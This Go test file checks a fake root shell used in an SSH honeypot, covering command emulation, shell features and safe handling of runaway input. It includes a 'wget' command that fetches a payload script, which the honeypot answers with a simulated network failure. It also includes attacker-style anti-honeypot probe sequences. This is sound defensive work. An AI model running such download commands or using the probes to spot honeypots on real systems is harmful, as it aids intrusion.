package sshpot

import (
	"strconv"
	"strings"
	"testing"
)

func TestFakeShellCommandsAndState(t *testing.T) {
	sh := NewFakeShell("root", "192.0.2.100")

	if got := sh.Prompt(); got != "root@prod-web-01:~# " {
		t.Fatalf("unexpected initial prompt: %q", got)
	}

	out, code, exit := sh.Execute("whoami && id")
	if code != 0 || exit || !strings.Contains(out, "root") || !strings.Contains(out, "uid=0(root)") {
		t.Fatalf("unexpected whoami && id result: out=%q code=%d exit=%v", out, code, exit)
	}

	out, code, _ = sh.Execute("cd /etc && pwd && cat hostname")
	if code != 0 || !strings.Contains(out, "/etc\nprod-web-01") {
		t.Fatalf("unexpected cd/pwd/cat result: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute("cat /nonexistent")
	if code != 1 || !strings.Contains(out, "No such file or directory") {
		t.Fatalf("expected error on missing file, got out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute("unknown-binary")
	if code != 127 || !strings.Contains(out, "command not found") {
		t.Fatalf("expected 127 on unknown command, got out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute("history")
	if code != 0 || !strings.Contains(out, "whoami && id") || !strings.Contains(out, "unknown-binary") {
		t.Fatalf("expected commands in history, got %q", out)
	}

	out, code, _ = sh.Execute("wget http://example.com/payload.sh")
	if code == 0 || !strings.Contains(out, "Temporary failure in name resolution") {
		t.Fatalf("expected simulated network failure without real request, got out=%q code=%d", out, code)
	}

	// Bare `exit` inherits last command status (4 from wget), while `exit 0` returns 0.
	_, code, exit = sh.Execute("exit")
	if !exit || code != 4 {
		t.Fatalf("expected exit=true, code=4 (inherited), got exit=%v code=%d", exit, code)
	}

	_, code, exit = sh.Execute("exit 0")
	if !exit || code != 0 {
		t.Fatalf("expected exit=true, code=0, got exit=%v code=%d", exit, code)
	}
}

func extractPIDToken(t *testing.T, out, prefix string) int {
	t.Helper()
	trimmed := strings.TrimSpace(out)
	if !strings.HasPrefix(trimmed, prefix+"|") {
		t.Fatalf("expected prefix %q in PID output %q", prefix+"|", out)
	}
	valStr := strings.TrimPrefix(trimmed, prefix+"|")
	pid, err := strconv.Atoi(valStr)
	if err != nil || pid <= 0 {
		t.Fatalf("expected positive integer PID in %q, got %q (err=%v)", out, valStr, err)
	}
	return pid
}

func TestFakeShellAntiHoneypotProbes(t *testing.T) {
	sh := NewFakeShell("root", "2.57.122.209")

	// Round 1: sh -c probe sequence (token b51387ac61563397ba0328e4ef893736)
	out, code, exit := sh.Execute(`sh -c 'printf '\''\n%s|%s\n'\'' '\''check_b51387ac61563397ba0328e4ef893736_small_control'\'' '\''check_b51387ac61563397ba0328e4ef893736'\'''`)
	if code != 0 || exit || out != "\ncheck_b51387ac61563397ba0328e4ef893736_small_control|check_b51387ac61563397ba0328e4ef893736\n" {
		t.Fatalf("round 1 control mismatch: out=%q code=%d exit=%v", out, code, exit)
	}

	out, code, _ = sh.Execute(`sh -c 'printf '\''\n%s|%s\n'\'' '\''check_b51387ac61563397ba0328e4ef893736_small_math'\'' "$((494*48+87))"'`)
	if code != 0 || out != "\ncheck_b51387ac61563397ba0328e4ef893736_small_math|23799\n" {
		t.Fatalf("round 1 math mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`sh -c 'printf '\''\n%s|%s\n'\'' '\''check_b51387ac61563397ba0328e4ef893736_small_pid'\'' "$$"'`)
	if code != 0 {
		t.Fatalf("round 1 pid failed: code=%d out=%q", code, out)
	}
	pidSub1 := extractPIDToken(t, out, "check_b51387ac61563397ba0328e4ef893736_small_pid")

	out, code, _ = sh.Execute(`sh -c 'set -- '\''check_b51387ac61563397ba0328e4ef893736_arg1'\'' '\''check_b51387ac61563397ba0328e4ef893736_arg2'\''; printf '\''\n%s|%s\n'\'' '\''check_b51387ac61563397ba0328e4ef893736_small_positional'\'' "$#|$1|$2"'`)
	if code != 0 || out != "\ncheck_b51387ac61563397ba0328e4ef893736_small_positional|2|check_b51387ac61563397ba0328e4ef893736_arg1|check_b51387ac61563397ba0328e4ef893736_arg2\n" {
		t.Fatalf("round 1 positional mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`sh -c 'f_check_b51387ac61563397ba0328e4ef893736() { printf '\''\n%s|%s\n'\'' '\''check_b51387ac61563397ba0328e4ef893736_small_function'\'' "$1|$#"; }; f_check_b51387ac61563397ba0328e4ef893736 '\''check_b51387ac61563397ba0328e4ef893736_function_value'\'''`)
	if code != 0 || out != "\ncheck_b51387ac61563397ba0328e4ef893736_small_function|check_b51387ac61563397ba0328e4ef893736_function_value|1\n" {
		t.Fatalf("round 1 function mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`sh -c 'printf '\''\n%s\n'\'' '\''check_b51387ac61563397ba0328e4ef893736_small_done'\'''`)
	if code != 0 || out != "\ncheck_b51387ac61563397ba0328e4ef893736_small_done\n" {
		t.Fatalf("round 1 done mismatch: out=%q code=%d", out, code)
	}

	// Round 2: sh -c probe sequence (token 0dd8067553378b63d2405c6bea8cc52e)
	out, code, _ = sh.Execute(`sh -c 'printf '\''\n%s|%s\n'\'' '\''check_0dd8067553378b63d2405c6bea8cc52e_small_control'\'' '\''check_0dd8067553378b63d2405c6bea8cc52e'\'''`)
	if code != 0 || out != "\ncheck_0dd8067553378b63d2405c6bea8cc52e_small_control|check_0dd8067553378b63d2405c6bea8cc52e\n" {
		t.Fatalf("round 2 control mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`sh -c 'printf '\''\n%s|%s\n'\'' '\''check_0dd8067553378b63d2405c6bea8cc52e_small_math'\'' "$((554*663+53))"'`)
	if code != 0 || out != "\ncheck_0dd8067553378b63d2405c6bea8cc52e_small_math|367355\n" {
		t.Fatalf("round 2 math mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`sh -c 'printf '\''\n%s|%s\n'\'' '\''check_0dd8067553378b63d2405c6bea8cc52e_small_pid'\'' "$$"'`)
	if code != 0 {
		t.Fatalf("round 2 pid failed: code=%d out=%q", code, out)
	}
	pidSub2 := extractPIDToken(t, out, "check_0dd8067553378b63d2405c6bea8cc52e_small_pid")
	if pidSub2 == pidSub1 {
		t.Fatalf("expected distinct subshell PIDs for separate sh -c invocations, both were %d", pidSub1)
	}

	out, code, _ = sh.Execute(`sh -c 'set -- '\''check_0dd8067553378b63d2405c6bea8cc52e_arg1'\'' '\''check_0dd8067553378b63d2405c6bea8cc52e_arg2'\''; printf '\''\n%s|%s\n'\'' '\''check_0dd8067553378b63d2405c6bea8cc52e_small_positional'\'' "$#|$1|$2"'`)
	if code != 0 || out != "\ncheck_0dd8067553378b63d2405c6bea8cc52e_small_positional|2|check_0dd8067553378b63d2405c6bea8cc52e_arg1|check_0dd8067553378b63d2405c6bea8cc52e_arg2\n" {
		t.Fatalf("round 2 positional mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`sh -c 'f_check_0dd8067553378b63d2405c6bea8cc52e() { printf '\''\n%s|%s\n'\'' '\''check_0dd8067553378b63d2405c6bea8cc52e_small_function'\'' "$1|$#"; }; f_check_0dd8067553378b63d2405c6bea8cc52e '\''check_0dd8067553378b63d2405c6bea8cc52e_function_value'\'''`)
	if code != 0 || out != "\ncheck_0dd8067553378b63d2405c6bea8cc52e_small_function|check_0dd8067553378b63d2405c6bea8cc52e_function_value|1\n" {
		t.Fatalf("round 2 function mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`sh -c 'printf '\''\n%s\n'\'' '\''check_0dd8067553378b63d2405c6bea8cc52e_small_done'\'''`)
	if code != 0 || out != "\ncheck_0dd8067553378b63d2405c6bea8cc52e_small_done\n" {
		t.Fatalf("round 2 done mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`echo; echo 'check_b89182d011d85ed1685afd3e34910b9c_transport_done'`)
	if code != 0 || out != "\ncheck_b89182d011d85ed1685afd3e34910b9c_transport_done\n" {
		t.Fatalf("transport 1 done mismatch: out=%q code=%d", out, code)
	}

	// Round 3: interactive shell probe sequence (token 62960178f10ae4294642854a5d0bdb6b)
	out, code, _ = sh.Execute(`echo 'check_62960178f10ae4294642854a5d0bdb6b_small_control|check_62960178f10ae4294642854a5d0bdb6b'`)
	if code != 0 || out != "check_62960178f10ae4294642854a5d0bdb6b_small_control|check_62960178f10ae4294642854a5d0bdb6b\n" {
		t.Fatalf("round 3 control mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`echo 'check_62960178f10ae4294642854a5d0bdb6b_small_math|'"$((314*377+19))"`)
	if code != 0 || out != "check_62960178f10ae4294642854a5d0bdb6b_small_math|118397\n" {
		t.Fatalf("round 3 math mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`echo 'check_62960178f10ae4294642854a5d0bdb6b_small_pid|'"$$"`)
	if code != 0 {
		t.Fatalf("round 3 pid failed: code=%d out=%q", code, out)
	}
	pidParent1 := extractPIDToken(t, out, "check_62960178f10ae4294642854a5d0bdb6b_small_pid")
	if pidParent1 == pidSub1 || pidParent1 == pidSub2 {
		t.Fatalf("expected parent shell PID (%d) to differ from subshell PIDs (%d, %d)", pidParent1, pidSub1, pidSub2)
	}

	out, code, _ = sh.Execute(`set -- 'check_62960178f10ae4294642854a5d0bdb6b_arg1' 'check_62960178f10ae4294642854a5d0bdb6b_arg2'; echo 'check_62960178f10ae4294642854a5d0bdb6b_small_positional|'"$#|$1|$2"`)
	if code != 0 || out != "check_62960178f10ae4294642854a5d0bdb6b_small_positional|2|check_62960178f10ae4294642854a5d0bdb6b_arg1|check_62960178f10ae4294642854a5d0bdb6b_arg2\n" {
		t.Fatalf("round 3 positional mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`f_check_62960178f10ae4294642854a5d0bdb6b() { echo 'check_62960178f10ae4294642854a5d0bdb6b_small_function|'"$1|$#"; }; f_check_62960178f10ae4294642854a5d0bdb6b 'check_62960178f10ae4294642854a5d0bdb6b_function_value'`)
	if code != 0 || out != "check_62960178f10ae4294642854a5d0bdb6b_small_function|check_62960178f10ae4294642854a5d0bdb6b_function_value|1\n" {
		t.Fatalf("round 3 function mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`echo 'check_62960178f10ae4294642854a5d0bdb6b_small_done'`)
	if code != 0 || out != "check_62960178f10ae4294642854a5d0bdb6b_small_done\n" {
		t.Fatalf("round 3 done mismatch: out=%q code=%d", out, code)
	}

	// Round 4: interactive shell probe sequence (token c3090d54b00d2da161d9a8e592649f5f)
	out, code, _ = sh.Execute(`echo 'check_c3090d54b00d2da161d9a8e592649f5f_small_control|check_c3090d54b00d2da161d9a8e592649f5f'`)
	if code != 0 || out != "check_c3090d54b00d2da161d9a8e592649f5f_small_control|check_c3090d54b00d2da161d9a8e592649f5f\n" {
		t.Fatalf("round 4 control mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`echo 'check_c3090d54b00d2da161d9a8e592649f5f_small_math|'"$((80*440+72))"`)
	if code != 0 || out != "check_c3090d54b00d2da161d9a8e592649f5f_small_math|35272\n" {
		t.Fatalf("round 4 math mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`echo 'check_c3090d54b00d2da161d9a8e592649f5f_small_pid|'"$$"`)
	if code != 0 {
		t.Fatalf("round 4 pid failed: code=%d out=%q", code, out)
	}
	pidParent2 := extractPIDToken(t, out, "check_c3090d54b00d2da161d9a8e592649f5f_small_pid")
	if pidParent2 != pidParent1 {
		t.Fatalf("expected consistent parent shell PID across commands (%d vs %d)", pidParent1, pidParent2)
	}

	out, code, _ = sh.Execute(`set -- 'check_c3090d54b00d2da161d9a8e592649f5f_arg1' 'check_c3090d54b00d2da161d9a8e592649f5f_arg2'; echo 'check_c3090d54b00d2da161d9a8e592649f5f_small_positional|'"$#|$1|$2"`)
	if code != 0 || out != "check_c3090d54b00d2da161d9a8e592649f5f_small_positional|2|check_c3090d54b00d2da161d9a8e592649f5f_arg1|check_c3090d54b00d2da161d9a8e592649f5f_arg2\n" {
		t.Fatalf("round 4 positional mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`f_check_c3090d54b00d2da161d9a8e592649f5f() { echo 'check_c3090d54b00d2da161d9a8e592649f5f_small_function|'"$1|$#"; }; f_check_c3090d54b00d2da161d9a8e592649f5f 'check_c3090d54b00d2da161d9a8e592649f5f_function_value'`)
	if code != 0 || out != "check_c3090d54b00d2da161d9a8e592649f5f_small_function|check_c3090d54b00d2da161d9a8e592649f5f_function_value|1\n" {
		t.Fatalf("round 4 function mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`echo 'check_c3090d54b00d2da161d9a8e592649f5f_small_done'`)
	if code != 0 || out != "check_c3090d54b00d2da161d9a8e592649f5f_small_done\n" {
		t.Fatalf("round 4 done mismatch: out=%q code=%d", out, code)
	}

	out, code, _ = sh.Execute(`echo; echo 'check_6baef844579470bcc944b5bca9d18140_transport_done'`)
	if code != 0 || out != "\ncheck_6baef844579470bcc944b5bca9d18140_transport_done\n" {
		t.Fatalf("transport 2 done mismatch: out=%q code=%d", out, code)
	}
}

func TestFakeShellPOSIXFeaturesAndSafety(t *testing.T) {
	sh := NewFakeShell("root", "192.0.2.55")

	// Command status $? and || fallback
	out, code, _ := sh.Execute(`false || echo "fallback:$?"`)
	if code != 0 || out != "fallback:1\n" {
		t.Fatalf("expected || fallback with $?, got out=%q code=%d", out, code)
	}

	// Variables, ${VAR:-default}, ${#VAR}, and command substitution $(...)
	out, code, _ = sh.Execute(`FOO=hello; echo "${FOO}|${#FOO}|${BAR:-def}|$(echo sub)"`)
	if code != 0 || out != "hello|5|def|sub\n" {
		t.Fatalf("unexpected variable/subshell expansion: out=%q code=%d", out, code)
	}

	// Subshell exit must not terminate outer session
	out, code, exit := sh.Execute(`sh -c 'echo inside; exit 7'`)
	if exit || code != 7 || out != "inside\n" {
		t.Fatalf("subshell exit leaked or mismatched: out=%q code=%d exit=%v", out, code, exit)
	}

	// echo -n and -e
	out, code, _ = sh.Execute(`echo -ne "a\tb"`)
	if code != 0 || out != "a\tb" {
		t.Fatalf("unexpected echo -ne output: out=%q code=%d", out, code)
	}

	// command -v and redirection >/dev/null
	out, code, _ = sh.Execute(`command -v scp >/dev/null 2>&1 || which scp >/dev/null 2>&1`)
	if code != 0 || out != "" {
		t.Fatalf("expected silent success on command -v scp >/dev/null, got out=%q code=%d", out, code)
	}

	// Arithmetic division by zero must not panic
	out, code, _ = sh.Execute(`echo "$((10/0))"`)
	if code != 0 || out != "0\n" {
		t.Fatalf("unexpected div-by-zero handling: out=%q code=%d", out, code)
	}

	// Infinite function recursion must be bounded safely
	_, code, exit = sh.Execute(`boom() { boom; }; boom`)
	if exit || code == 0 {
		t.Fatalf("expected bounded failure on infinite recursion, got code=%d exit=%v", code, exit)
	}
}
